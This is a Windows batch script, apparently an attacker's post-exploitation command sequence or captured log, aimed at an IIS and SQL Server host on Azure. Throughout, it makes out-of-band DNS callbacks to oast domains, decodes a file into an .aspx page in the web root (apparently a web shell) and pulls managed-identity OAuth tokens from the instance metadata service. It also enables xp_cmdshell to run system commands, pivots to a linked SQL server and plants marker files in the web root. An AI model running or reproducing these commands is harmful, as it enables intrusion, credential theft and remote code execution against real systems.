@echo off
whoami
nslookup REDACTED.REDACTED.oast.fun
ping -n 1 REDACTED.REDACTED.oast.fun
nslookup REDACTED.REDACTED.oast.me
hostname
dir C:\inetpub\wwwroot
certutil -decode C:\Windows\Temp\u.b64 C:\inetpub\wwwroot\favicon_.aspx
systeminfo
wmic logicaldisk get caption,description
tasklist /fi "imagename eq sqlservr.exe"
ipconfig
sc query type= service state= all
dir /s /b C:\inetpub\web.config C:\WindowsAzure\*web.config
curl -s -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" -o C:\Temp\imid.json
curl -s -H Metadata:true "http://169.254.169.254/metadata/instance?api-version=2021-02-01" -o C:\Temp\imds.json
curl -s -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://database.windows.net/" -o C:\Temp\imsql.json
sqlcmd -S localhost -E -Q "SELECT name FROM sys.servers WHERE is_linked=1"
sqlcmd -S localhost -E -Q "SELECT name,is_rpc_out_enabled FROM sys.servers WHERE is_linked=1"
sqlcmd -S REDACTED -h-1 -Q "SELECT SYSTEM_USER, SUSER_SNAME(), @@SERVERNAME, IS_SRVROLEMEMBER('sysadmin')"
whoami /priv
sqlcmd -S REDACTED -h-1 -Q "EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE; SELECT value_in_use FROM sys.configurations WHERE name='xp_cmdshell'"
sqlcmd -S REDACTED -h-1 -Q "EXEC xp_cmdshell 'whoami'"
sqlcmd -S REDACTED -h-1 -Q "EXEC xp_cmdshell 'hostname'"
sqlcmd -S localhost -E -W -h-1 -Q "EXEC('SELECT SYSTEM_USER, @@SERVERNAME, IS_SRVROLEMEMBER(''sysadmin'')') AT [REDACTED]"
cmd /c whoami > C:\Users\Public\agent_who.txt & echo REDACTED > C:\Users\Public\agent_mark.txt & copy /y C:\Users\Public\agent_mark.txt C:\inetpub\wwwroot\favicon_.txt
cmd /c type \\REDACTED\C$\Users\Public\agent_whoami.txt
